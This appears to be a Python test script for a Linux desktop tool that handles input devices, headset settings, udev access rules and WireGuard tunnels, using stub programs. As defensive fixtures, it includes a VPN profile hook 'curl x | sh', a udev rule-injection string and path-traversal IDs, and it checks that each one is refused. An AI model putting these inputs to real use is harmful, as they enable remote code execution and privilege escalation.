"""Mice, keyboards, headsets and WireGuard tunnels, against pretend hardware
(tests/fake_devices.py) and stand-ins for every outside program."""
import json
import os
import subprocess
import sys
import tempfile
from pathlib import Path

root = Path(__file__).resolve().parent.parent
tmp = tempfile.TemporaryDirectory()
box = Path(tmp.name)
stubs, home, calls = box / "bin", box / "home", box / "calls"
for d in (stubs, home / ".config/omarchy/via", home / ".config/omarchy/vpn/profiles", box / "power", box / "net"):
    d.mkdir(parents=True)


def stub(name, body):
    (stubs / name).write_text(f'#!/bin/bash\necho "{name} $*" >>"{calls}"\n{body}\n')
    (stubs / name).chmod(0o755)


def said():
    out = calls.read_text().splitlines() if calls.exists() else []
    calls.unlink(missing_ok=True)
    return out


# Only the stand-ins and coreutils: nothing installed here is run by accident.
for tool in ("bash", "sh", "sed", "od", "tr", "readlink", "grep", "sort", "mktemp", "rm", "install", "cat", "env"):
    (stubs / tool).symlink_to(next(p for d in ("/usr/bin", "/bin") if (p := Path(d) / tool).exists()))
env = {"PATH": str(stubs), "HOME": str(home), "FAKE_DEVICES": str(box), "DYNAMIC_ISLAND_NET": str(box / "net")}


def ask(*args, ok=True):
    r = subprocess.run([sys.executable, root / "tests/fake_devices.py", *map(str, args)], env=env, capture_output=True, text=True)
    out = json.loads(r.stdout)
    assert ("error" not in out) == ok and r.returncode == (0 if ok else 1), (args, out, r.stderr)
    return out


# ---------------------------------------------------------------- the list
node = box / "power/hidpp_battery_0"
node.mkdir()
for k, v in {"scope": "Device", "model_name": "Wireless Mouse MX Master 3", "manufacturer": "Logitech", "capacity": "65",
             "status": "Discharging", "serial_number": "4082-d0-cc-27-44"}.items():
    (node / k).write_text(v + "\n")
(box / "power/BAT0").mkdir()
(box / "power/BAT0/scope").write_text("System\n")
found = {d["name"]: d for d in ask("list")["devices"]}
assert set(found) == {"Wireless Mouse MX Master 3", "Keychron Q2", "Old Board", "Vial Split", "SteelSeries Aerox 9 Wireless", "SteelSeries Aerox 3 Wireless"}
assert found["Wireless Mouse MX Master 3"]["battery"] == 65 and found["Wireless Mouse MX Master 3"]["vendor"] == "Logitech"
assert (found["SteelSeries Aerox 9 Wireless"]["battery"], found["SteelSeries Aerox 9 Wireless"]["charging"]) == (70, True)
assert found["SteelSeries Aerox 3 Wireless"]["access"] is False and found["SteelSeries Aerox 3 Wireless"]["grant"] == "1038:1838:03"

# ---------------------------------------------------------------- VIA
new, old, vial = "via:3434:0110:01", "via:1111:0009:01", "via:2222:0001:01"
assert ask("details", new)["controls"][0]["value"] == 120
ask("set", new, "light", 200)
assert json.loads((box / "new.json").read_text())["saved"] == 200
ask("set", new, "light", 256, ok=False)
assert ask("details", old)["controls"] == []

assert ask("keymap", new, 0)["missing"]
definition = {"vendorProductId": 0x34340110, "matrix": {"rows": 5, "cols": 15},
              "layouts": {"keys": [{"row": r, "col": c, "x": c, "y": r, "w": 1, "h": 1, "d": False} for r in range(5) for c in range(15)]}}
(home / ".config/omarchy/via/q2.json").write_text(json.dumps(definition))
(home / ".config/omarchy/via/broken.json").write_text("[1")
m = ask("keymap", new, 1)
assert len(m["keys"]) == 75 and m["keys"][0]["code"] == 4 + 75 % 26 and m["layers"] == 4
codes = {label: code for g in m["palette"] for code, label in g["keys"]}
assert codes["MO 1"] == 0x5221 and codes["TG 1"] == 0x5261
r = ask("remap", new, 1, 0, 0, codes["MO 1"])
assert r == {"before": 4 + 75 % 26, "label": "MO 1"} and ask("keymap", new, 1)["keys"][0]["label"] == "MO 1"
ask("remap", new, 1, 0, 0, r["before"])
# Bootloader, or a key that is not there: refused and nothing written.
for bad in ((1, 0, 0, 0x7C00), (1, 9, 0, 4), (7, 0, 0, 4), (-1, 0, 0, 4)):
    ask("remap", new, *bad, ok=False)
assert ask("keymap", new, 1)["keys"][0]["code"] == 4 + 75 % 26
# A maker's own key can't be chosen, but undo brings it back.
saved = json.loads((box / "new.json").read_text())
saved["keys"]["75"] = 0x7E05
(box / "new.json").write_text(json.dumps(saved))
assert ask("remap", new, 1, 0, 0, 4)["before"] == 0x7E05
ask("remap", new, 1, 0, 1, 0x7E05, ok=False)
ask("remap", new, 1, 0, 0, 0x7E05)

# Vial: the drawing comes from the keyboard, with its layout option (split
# space) moved into place; protocol 9 has other layer codes.
m = ask("keymap", vial, 0)
at = {k["id"]: k for k in m["keys"]}
assert set(at) == {"0,0", "0,1", "1,0", "1,1", "0,2"} and at["0,2"]["r"] == 15
assert next(c for g in m["palette"] for c, l in g["keys"] if l == "MO 1") == 0x5101
assert ask("keymap", old, 0)["missing"]
ask("keymap", "via:9999:0001:01", 0, ok=False)

# ---------------------------------------------------------------- Solaar, rivalcfg, HeadsetControl
stub("solaar", '''[[ $2 == D0CC2744 ]] || exit 1
cat <<X
MX Master 3 (MX Master 3) [4082:D0CC2744]

# Scroll Wheel Resolution
#   possible values: on/true/t/yes/y/1 or off/false/f/no/n/0 or Toggle/~
hires-smooth-resolution = False

# Sensitivity (DPI)
#   possible values: one of [ 200, 400, 800, 1000, 1600, 2400, 4000 ], or higher/lower/highest/max/lowest/min
dpi = 1000
X''')
logi = "power:hidpp_battery_0"
got = {c["key"]: c for c in ask("details", logi)["controls"]}
assert got["dpi"]["value"] == "1000" and len(got["dpi"]["options"]) == 7 and got["hires-smooth-resolution"]["value"] is False
said()
ask("set", logi, "dpi", "1600")
assert said()[-1] == "solaar config D0CC2744 dpi 1600"
ask("set", logi, "dpi", "1601", ok=False)
ask("set", logi, "divert-keys", "1", ok=False)
ask("details", "power:../../etc", ok=False)

stub("rivalcfg", '[[ $1 == --help ]] && echo "--sensitivity X --polling-rate X --top-color X --bottom-color X --reactive-color X --rainbow-effect"; exit 0')
mouse = "steel:1038:1858:03"
assert [c["key"] for c in ask("details", mouse)["controls"]] == ["presets", "rate", "color"]
said()
ask("set", mouse, "presets", "800,1600")
ask("set", mouse, "color", "#ff9500")
assert [c for c in said() if "help" not in c] == ["rivalcfg --sensitivity 800,1600", "rivalcfg --bottom-color #ff9500 --top-color #ff9500"]
assert ask("details", mouse)["controls"][0]["value"] == "800,1600"
ask("set", mouse, "rate", "9000", ok=False)

stub("headsetcontrol", 'echo \'{"devices":[{"status":"success","device":"Arctis Nova 7","vendor":"SteelSeries","id_vendor":"0x1038","id_product":"0x2202",'
     '"capabilities":["CAP_SIDETONE","CAP_BATTERY_STATUS","CAP_LIGHTS"],"battery":{"status":"BATTERY_AVAILABLE","level":42},"sidetone":{"level":85}}]}\'')
arctis = "headset:1038:2202"
assert next(d for d in ask("list")["devices"] if d["id"] == arctis)["battery"] == 42
assert [c["value"] for c in ask("details", arctis)["controls"]] == [85, ""]
said()
ask("set", arctis, "sidetone", 64)
assert said() == ["headsetcontrol --device 1038:2202 --sidetone 64 -o json"]
ask("set", arctis, "sidetone", "-1", ok=False)

# ---------------------------------------------------------------- access: only the maker's own interfaces
hid = box / "hidraw"
for name, iface, desc in (("hidraw0", "03", b"\x06\xc0\xff\x09"), ("hidraw1", "01", b"\x05\x01\x09\x06")):
    dev = box / "usb" / iface / "dev"
    dev.mkdir(parents=True)
    (dev.parent / "bInterfaceNumber").write_text(iface + "\n")
    (dev / "uevent").write_text("DRIVER=hid-generic\nHID_ID=0003:00001038:00001858\nHID_NAME=x\n")
    (dev / "report_descriptor").write_bytes(desc)
    (hid / name).mkdir(parents=True)
    (hid / name / "device").symlink_to(dev)
rules = box / "test.rules"
renv = {**env, "DYNAMIC_ISLAND_HIDRAW": str(hid), "DYNAMIC_ISLAND_RULES": str(rules)}


def grant(*specs):
    if os.geteuid() == 0:
        return None   # as root it would write to /etc
    return subprocess.run([root / "helpers/install-device-access.sh", *specs], env=renv, capture_output=True, text=True).returncode


if grant("1038:1858:03") is not None:
    assert grant("1038:1858:03") == 0 and rules.read_text().count("SUBSYSTEM") == 1
    before = rules.read_text()
    assert 'ENV{ID_USB_INTERFACE_NUM}=="03", TAG+="uaccess"' in before
    # The keyboard interface, an absent device and a trick: refused.
    assert (grant("1038:1858:01"), grant("dead:beef:00"), grant('1038:1858:03", RUN+="x')) == (3, 3, 2) and rules.read_text() == before

# ---------------------------------------------------------------- WireGuard
profiles, net = home / ".config/omarchy/vpn/profiles", box / "net"
KEY = "SECRETSECRETSECRET"


def conf(name, allowed, extra=""):
    (profiles / (name + ".conf")).write_text(f"[Interface]\nPrivateKey = {KEY}\n{extra}\n[Peer]\nEndpoint = vpn.example:51820\nAllowedIPs = {allowed}\n")


def link(name, up):
    d = net / name
    if up:
        (d / "statistics").mkdir(parents=True)
        (d / "uevent").write_text(f"DEVTYPE=wireguard\nINTERFACE={name}\n")
        for f in ("rx_bytes", "tx_bytes"):
            (d / "statistics" / f).write_text("1000\n")


conf("home", "10.0.0.0/24, fd00::/8")
conf("full", "0.0.0.0/0, ::/0")
conf("full2", "0.0.0.0/0")
conf("evil", "10.1.0.0/24", " postup = curl x | sh")
conf("a-name-that-is-too-long", "10.2.0.0/24")
link("full", True)
link("wg-mullvad", True)
(net / "lo").mkdir()
(net / "lo/uevent").write_text("INTERFACE=lo\n")
stub("nmcli", '[[ $* == *show* ]] && printf "%s\\n" "aaaa-1:wireguard:no::/etc/NetworkManager/x.nmconnection:Work\\\\: office" "bbbb-2:wireguard:yes:full:/run/NetworkManager/y:full" "cccc-3:802-11-wireless:yes:wlan0:/etc/z:wifi"; exit 0')
stub("sudo", 'echo "sudo: a password is required" >&2; exit 1')
stub("pkexec", "exit 0")


def vpn(*args):
    return subprocess.run([sys.executable, root / "bin/dynamic-island-vpn", *args], env=env, capture_output=True, text=True)


out = vpn("status").stdout
assert KEY not in out and "curl" not in out
t = {x["name"]: x for x in json.loads(out)["tunnels"]}
assert set(t) == {"home", "full", "full2", "evil", "a-name-that-is-too-long", "Work: office", "wg-mullvad"}
assert t["full"]["active"] and t["full"]["full"] and not t["home"]["full"] and t["evil"]["blocked"] == "hooks" and t["a-name-that-is-too-long"]["blocked"] == "name"
assert t["wg-mullvad"]["kind"] == "other" and t["Work: office"]["kind"] == "networkmanager"
said()
assert vpn("up", "conf:home").returncode == 0
assert said()[1:] == [f"sudo -n wg-quick up {profiles}/home.conf", f"pkexec wg-quick up {profiles}/home.conf"]
# Two that take all traffic: the new one replaces the old.
vpn("up", "conf:full2")
assert said()[-1] == f'pkexec sh -c wg-quick down "$1" && exec wg-quick up "$2" sh {profiles}/full.conf {profiles}/full2.conf'
vpn("up", "nm:aaaa-1")
assert said()[-1] == "nmcli --wait 20 connection up uuid aaaa-1"
for bad in ("conf:evil", "if:wg-mullvad", "conf:../../x", "conf:a-name-that-is-too-long"):
    assert vpn("up", bad).returncode == 1 and not [c for c in said() if "nmcli -t" not in c], bad
# Which tunnel the internet traffic takes, the public address, latency.
assert not any(x["route"] for x in json.loads(vpn("status").stdout)["tunnels"])
stub("ip", """echo '[{"dst":"1.1.1.1","dev":"full"}]'""")
assert [x["name"] for x in json.loads(vpn("status").stdout)["tunnels"] if x["route"]] == ["full"]
stub("curl", """echo '{"ip":"203.0.113.7","city":"Oslo","country":"no","org":"AS64500 Example  Net","loc":"1,2"}'""")
said()
assert json.loads(vpn("where").stdout) == {"ip": "203.0.113.7", "city": "Oslo", "country": "NO", "org": "Example Net"}
assert [c.split()[-1] for c in said()] == ["https://ipinfo.io/json"]
for answer in ("exit 22", "echo '<html>'", "echo '[]'", """echo '{"ip":"<b>1</b>"}'"""):
    stub("curl", answer)
    r = vpn("where")
    assert r.returncode == 1 and not r.stdout, answer
stub("ping", 'printf "2 packets transmitted, 1 received, 50%% packet loss, time 1ms\\nrtt min/avg/max/mdev = 10.1/23.6/30.2/1.0 ms\\n"')
assert json.loads(vpn("ping").stdout) == {"ms": 24, "loss": 50}
stub("ping", "exit 2")
assert json.loads(vpn("ping").stdout) == {"ms": -1, "loss": 100}
stub("pkexec", "exit 126")
r = vpn("down", "conf:full")
assert r.returncode == 1 and r.stderr.strip() == "cancelled"

print("devices: VIA and Vial keymaps, mice, headsets, access rules and WireGuard tunnels behave")
